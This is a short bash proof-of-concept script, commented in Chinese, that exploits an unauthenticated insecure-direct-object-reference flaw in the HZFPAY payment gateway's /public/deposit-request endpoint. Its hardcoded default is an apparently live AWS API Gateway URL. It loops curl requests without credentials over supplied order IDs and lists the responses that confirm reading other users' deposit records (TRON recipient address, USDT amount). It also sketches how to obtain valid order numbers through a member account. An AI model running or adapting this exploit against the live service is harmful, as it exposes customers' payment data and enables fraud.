#!/usr/bin/env bash
# HZFPAY /public/deposit-request 未授权读取任意充值单（IDOR）
# 用法: GW="https://<xxx>.execute-api.ap-northeast-1.amazonaws.com/prod/api/v1" \
#       bash hzfpay_deposit_request_idor.sh R20261103235217429681321 R20261104000415406910545 FAKE123
set -u
GW="${GW:-https://879qcfrs6b.execute-api.ap-northeast-1.amazonaws.com/prod/api/v1}"

for RID in "$@"; do
  echo "=== request_id=$RID"
  # 明确不带 Authorization / Cookie，模拟匿名
  curl -sk -w '\n[http %{http_code}]\n' \
    -H 'Accept: application/json' \
    --noproxy '*' \
    "${GW}/public/deposit-request?request_id=$(printf '%s' "$RID" | jq -sRr @uri)"
  echo
done

# 判据：
#  404 {"success":false,"message":"Deposit Request not found"}
#      -> 订单不存在/已过期（负控应得到此响应）
#  200 {"success":true,"data":{"recipient":"T...","network":"tron","currency":"USDT",
#        "amount":"10.000000000000000000","request_id":"R...","request_time":"...","timeout":30}}
#      -> 未授权成功；换不同订单号得到不同 amount、相同 recipient 即证明可跨单读取

# 平台侧关联（需自备会员 Bearer）：下单拿 orderNo
# curl -sk -H "Authorization: Bearer <TOKEN>" \
#   "https://<member-site>/api/recharge/online_pay?payChannelId=3&payType=USDT&amount=11"
#   -> 返回/跳转 https://ppaydt.hzfpay6688.com/deposit-address?request_id=<orderNo>